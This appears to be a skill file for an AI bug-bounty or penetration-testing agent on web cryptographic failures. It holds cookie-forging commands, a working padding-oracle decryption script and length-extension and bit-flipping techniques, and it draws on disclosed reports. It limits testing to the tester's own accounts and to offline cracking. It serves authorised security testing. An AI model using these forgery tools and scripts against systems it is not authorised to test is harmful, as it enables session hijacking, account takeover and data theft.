---
name: cryptographic_failures
description: Web-facing cryptography that breaks — guessable signing secrets, signatures that do not cover what matters, hash length extension, CBC padding oracles, reused nonces and reusable signatures — found from the outside and proved by forging a value the server accepts
---

# Cryptographic Failures

The paid reports are not about cipher suites. They are about tokens and
signatures an attacker can **forge**: a session cookie signed with `N/A`, a
redirect signature that is `md5(secret + url)`, an API HMAC that signs the
nonce but not the endpoint or body, encrypted blobs with no integrity check.
The proof is always the same: produce a value the server accepts that you
should not have been able to produce.

## Attack surface

| Artefact | Look for |
|---|---|
| Signed session cookies (Flask `session`, Django `sessionid` signed cookies, Express `cookie-session`, Rails `_session`, Laravel) | weak or default secret → forge any user |
| JWTs (HS256) | weak secret, `alg` confusion (see `authentication_jwt`) |
| Signed URLs (redirects, downloads, image proxies, unsubscribe links) | `hash(secret + data)` → length extension; signature not bound to all parameters; duplicate parameters |
| API request signing (HMAC headers) | which parts are signed: method? path? body? query order? timestamp? |
| Encrypted tokens/blobs in parameters or cookies | CBC without MAC → padding oracle; ECB → block shuffling; static IV |
| Reset, invite, unsubscribe tokens | predictable or reused (see `insecure_randomness`) |
| Webhook signatures | verification optional, timing-unsafe compare, signature over the wrong bytes |

## Detection — probe and signal

| Probe | Vulnerable signal |
|---|---|
| Known/default framework keys first: `badsecrets <cookie-or-token>` offline, or `badsecrets -u https://target/` (Flask, Django, Rails, Laravel `APP_KEY`, Express, Symfony, ASP.NET `__VIEWSTATE`/machineKey, Telerik, JWT) | key identified → forge |
| Crack signed cookies/JWTs offline against wordlists: `badsecrets` first (installed, many frameworks), then `flask-unsign` (`pip install flask-unsign`) `--unsign --cookie '<c>' --no-literal-eval` (built-in list) or `--wordlist /opt/wordlists/passwords/jwt-secrets.txt`; JWT with `jwt_tool -C` or `john --format=HMAC-SHA256` | secret recovered → re-sign a cookie as another user (`flask-unsign --sign --cookie "{'user_id': <B>}" --secret '<s>'`) and the server accepts it |
| Change one parameter not obviously covered by a signature (path, method, body, duplicate param, parameter order) | request still accepted → the signature does not bind it |
| For `h(secret‖msg)` style signatures (MD5/SHA-1/SHA-256, not HMAC): length extension appending `&url=...` | extended message + forged hash accepted. No extension tool in the sandbox: write it in Python (pure-Python hash seeded with the known digest as its state, message length = guessed secret length + data + padding; loop secret lengths 8–64) |
| Flip bytes in the last block of an encrypted parameter | distinct errors for padding vs. content (padding oracle) |
| Swap or repeat 16-byte blocks of an encrypted token | structured change in the decrypted result (ECB) |
| Replay a signed request or signature on different content | accepted: no nonce/timestamp binding |
| Two tokens issued close together | shared prefixes, timestamps, counters |

Crack offline only, against values you obtained legitimately; never brute-force a live endpoint.

### Padding oracle — decrypt one block of your own token

No padbuster in the sandbox. First find the oracle: flip the last byte of the
second-to-last block and compare responses (a padding error vs a
decrypted-garbage error vs success). Then, at low rate:

```python
import requests, base64
BS = 16
def oracle(tok: bytes) -> bool:            # True when the server accepts the padding
    r = requests.get("https://target/item", params={"t": base64.b64encode(tok).decode()}, timeout=15)
    return "Padding" not in r.text          # replace with the signal you found
def decrypt_block(prev: bytes, blk: bytes) -> bytes:
    inter = bytearray(BS)
    for pad in range(1, BS + 1):
        for g in range(256):
            fake = bytearray(BS)
            for j in range(1, pad): fake[-j] = inter[-j] ^ pad
            fake[-pad] = g
            if not oracle(bytes(fake) + blk): continue
            if pad == 1:                    # rule out an accidental \x02\x02 ending
                fake[-2] ^= 1
                if not oracle(bytes(fake) + blk): continue
            inter[-pad] = g ^ pad; break
    return bytes(i ^ p for i, p in zip(inter, prev))
ct = base64.b64decode("<your token>")
print(decrypt_block(ct[-2*BS:-BS], ct[-BS:]))  # last block of plaintext
```

Up to 4,096 requests per block: decrypt one block of a token you own and
stop. The same intermediate bytes let you forge a block (`inter XOR wanted`):
that is the escalation to describe, not to run across the whole token.

## Proof standard

- The forged artefact and the server accepting it: a cookie signed with the
  recovered secret logging you in as your *second* test account, an extended
  URL passing validation, a modified signed request executing.
- How the secret was obtained (wordlist hit, default value) without publishing
  it in full when it is a production secret.
- For padding oracles: decrypt or forge one value you own; do not run a full
  key recovery against production.

## Anti-patterns

- "Uses SHA-1/MD5" or "TLS 1.0 enabled" with no forgery — informational.
- Reporting a JWT's readable payload as a leak (it is only encoded).
- Running online brute force against a signing endpoint.
- Cracking a secret and then using it on other users' accounts.

## Tells from disclosed reports
- **Signatures that don't cover the request.** CoinMate's API HMAC signed only a nonce, client id and key, not the endpoint or the body, so a captured signature authorised any other call. Work out exactly which fields go into a signature (from the JS or SDK), then change a field that isn't covered.
- **Default secrets left in config.** Kubernetes' elections site used Flask `SECRET_KEY = env('APP_KEY', 'test')`; Redash and Artifactory shipped default or empty keys. Run `badsecrets` against every session cookie and JWT you collect (it covers Flask, Rails, Django, Laravel, ASP.NET and JWT) before looking further.
- **Low-entropy invite and confirm tokens.** GitHub Enterprise management-console invites could be brute-forced. Collect five or more tokens of one kind and compare length, alphabet and whether they're time-based.
- **Leaked one-time links found by search.** Sorare device-confirmation links with tokens were indexed by Google (`site:target inurl:token`), and still worked once. Dork for `token=`, `reset`, `confirm`, `invite` and `magic` on the target's domains.
- **Private keys in shipped clients.** Slack's DTLS used a key already public, letting a MitM decrypt call media. Extract certificates and keys from desktop and mobile builds and check whether the private half ships too.
- **Media servers on their default certificate.** For WebRTC features, read the DTLS fingerprint (`a=fingerprint:sha-256 ...` in the SDP, or `about:webrtc-internals`) and compare it with the sample certs shipped by Janus, Jitsi, coturn and similar. A match means anyone holds the private key (Slack, $2000).
- **An encryption oracle plus a decryption sink is enough for CBC cut-and-paste.** Uber's `Redirect.aspx?EQ=<hex>` decrypted a URL and redirected to it, and another page printed `EQ` for a URL that contained attacker input (`?uuid=<anything>`). Encrypting chosen blocks and splicing them in gave `...@attacker.tld/?`, an open redirect. An 8-byte block size (ciphertext length a multiple of 8, last block `08`x8 when decrypted) points to DES/3DES. Look for any page that hands back the encrypted form of your input (Uber, $500).
- **Unauthenticated stream modes flip bit for bit.** CFB, OFB and CTR blobs with no MAC let you XOR a known plaintext byte into any value you want at the same offset. CBC does the same to the next block but garbles the block you flip. Flip `user_id`/`role` bytes in an encrypted cookie or token you own, then watch the response (ownCloud CFB, $350; Phabricator CBC without MAC, $750).
- **Length extension, end to end.** Zomato's `/redirect?u=<url>&t=<32 hex>` checked `t == md5(secret + u)`. Extending `u` with `%80%00...<length bytes><html>` and the forged `t` passed, and the payload showed up on the "Redirecting you to..." page as HTML injection. The clue: a 32/40/64-hex parameter next to the value it protects, which fails when you change the value (Zomato, $100).
- **Hashes that are not keyed are not signatures.** A DoD file-pickup cookie was `b64(id)-b64(sha512(id))` plus `b64(pw)-b64(sha512(pw))`, with no server secret. Rebuilding it skipped CAC auth and downloaded deleted and "locked" files. Decode every part of an auth cookie or token. If each part can be computed from values you know, mint one for another object (DoD, critical).
- **Product crypto CVEs that end in RCE.** Telerik `Telerik.Web.UI.DialogHandler.aspx` (CVE-2017-9248): brute the key with `dp_crypto`, open the DNN file manager, upload `.aspx`. PrimeFaces 5.x (CVE-2017-1000486): a weak, default-keyed `pfdrid` leads to EL injection. Fingerprint these from page source and probe them before custom crypto work (DoD, critical ×2).
- **Padding oracles in off-the-shelf products.** ASP.NET MS10-070 via `WebResource.axd?d=`/`ScriptResource.axd?d=`, and Oracle Access Manager `encquery` (CVE-2018-2879, OAMBuster). Check the parameter names first and decrypt one value as proof (DoD, high).
- **RS256→HS256 confusion lives in the legacy API version.** 8x8's `v1` verifier accepted HS256 tokens HMAC-signed with the RSA public key (from `/jwks.json`, `/.well-known/`, or recovered from two tokens), while newer endpoints pinned RS256. Test every API version and every endpoint family. Write endpoints that re-verify separately capped the impact at read-only (8x8, $1337).
- **Verification errors that count as success.** PHP `openssl_verify()` returns `-1` on error and `if (verify())` treats that as true (php-saml logout signatures). Send signatures that make the verifier error out (unknown algorithm URI, wrong key type, truncated or empty signature) instead of signatures that just fail to match (Nextcloud/php-saml).
- **Signed containers with duplicate members.** RubyGems checked the signature on the second `data.tar.gz` in a tar and installed the first, so a genuine signature covered forged contents (RubyGems, $1000). SAML signature wrapping (samlify) is the same trick in XML. Wherever a signature covers a zip, tar, XML or JSON document, add a second copy of the signed member or key and see which copy each stage reads.
- **Payment blobs that don't bind amount, merchant or single use.** RBK Money accepted one Apple Pay `paymentData` cryptogram on two merchants within 24h, and charged the amount from its own invoice request, not the amount the customer signed. Replay a captured payment token or checksum on a second order with a larger amount. A Zomato/Paytm checksum replay with no clear proof of loss was closed N/A (RBKmoney, high).
- **Webhook endpoints that skip the HMAC.** Shopify's sample Django app handled `/uninstall` without checking `X-Shopify-Hmac-Sha256`. Apps built from vendor templates often keep that gap. POST an unsigned or wrongly signed webhook body for a shop you own and see whether state changes.
- **Outbound TLS to user-chosen hosts without validation.** "Custom server", federation (ActivityPub), import-from-URL and integration features sometimes connect with `CURLOPT_SSL_VERIFYPEER=false`. Point the feature at a listener with a self-signed cert (`ncat --ssl -l 443`). If the request arrives with its body or credentials, validation is off. Bounties are low unless credentials go out (RelateIQ, Nextcloud Social).
- **Mobile and desktop clients that skip certificate checks.** Twitter iOS sent OAuth tokens through transparent Burp using its own *untrusted* CA, via a rogue AP with `iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080` ($2100). Same pattern in Acronis ($500/$250), Nextcloud desktop's embedded register page ($300) and Coinbase Android. The test is "no CA installed and traffic still decrypts". Missing pinning alone was closed as none (Shopify POS, Uber).
- **Plain-HTTP fetches of code or update metadata.** concrete5 fetched its update JSON over HTTP, and an admin could set the outbound proxy, so pointing the proxy at the attacker swapped the download URL → RCE. Build files resolving Maven/Gradle repos or deps over `http://` paid PortSwigger $1000, Twitter $280, OpenVPN $100. `yarn.lock` entries `resolved "http://registry..."` sent the npm `_authToken` in cleartext. In source review, grep build and lock files for `http://`.
- **Tokens sent through plain-HTTP links.** Slack's invite-reminder emails used `http://` click-tracking links that redirected to the token URL ($350). Weblate's confirmation links logged the user in over HTTP. Check reset, invite, confirm and magic links in every email for an `http://` hop.
- **Readable ViewState.** `__VIEWSTATE` without encryption is just base64 LosFormatter. Decode it for internal data (DoD, medium). If its MAC is also off, or badsecrets finds the machineKey, move to deserialization.
- **PHP `==` on hashes and HMACs is a type-juggling hole.** ExpressionEngine compared a signed value with `==`, so a `0e...` digest matched another `0e...` string, and the forged value reached `unserialize()` and then SQL injection. Look for hex-only signatures in PHP apps and try values that hash or parse as `0e<digits>`, or send an array instead of a string (ExpressionEngine #202774).
- **Encoded is not encrypted.** Rails `.travis.yml` `secure:` values and base64 blobs in config or cookies look protected but decode or use a public key. Decode before assuming a secret is hidden (Rails #1302395).
- **AEAD and JWE edge cases in libraries.** AES-GCM that accepts a truncated tag (send 4 bytes and brute-force it) hit Node (#3463949). JWE `ECDH-ES` with an attacker-chosen point not on the curve leaks the server key bit by bit (invalid-curve, $1000, #213437). `RSA1_5` JWE decrypt is open to Marvin-style timing. Only worth testing where the app decrypts JWEs you send.
- **Client-side crypto over HTTP protects nothing.** A DoD login page RSA-encrypted the password in JavaScript but was served over HTTP, so a MITM just swaps the script (#223936). The same holds for unsigned auto-updates (WordPress core update path #228854). The finding is the unprotected delivery channel.
- **Stream-cipher downgrade reuses the keystream.** Nextcloud's switch from CFB to CTR kept the same key and IV, so two ciphertexts XOR to the plaintexts' XOR (#742588). When an app can re-encrypt with a different mode under one key, compare ciphertexts of known plaintexts.
- **Persistent-login cookies that are the whole session.** HackerOne's `remember_user_token` alone granted a session without the session cookie (#49357). Removed or confirmed devices that stay valid (Coinbase #112496, #36594) belong here: test whether revoking a device, changing a password or removing an email actually kills old tokens.
- **Payment checksums reused across transactions.** Replay a captured checksum or HMAC against another order id, amount or merchant (Zomato/Paytm #762883 was closed N/A with no proof of loss; RBK Money paid).
- **What triagers closed as noise (~110 of 317 reports).** Scanner output for POODLE, SWEET32, BEAST, CRIME, BREACH, DROWN, TLS 1.0, short HSTS `max-age`, missing CAA/SPF/DMARC, SHA1 certs, 512-bit DKIM and ssh-audit algorithms. Also "`===` compared an HMAC in source" timing reports with no remote measurement, and SAST hits for `new Random()` inside third-party libraries. All got 0 or N/A. Report these only with a working exploit against the target.
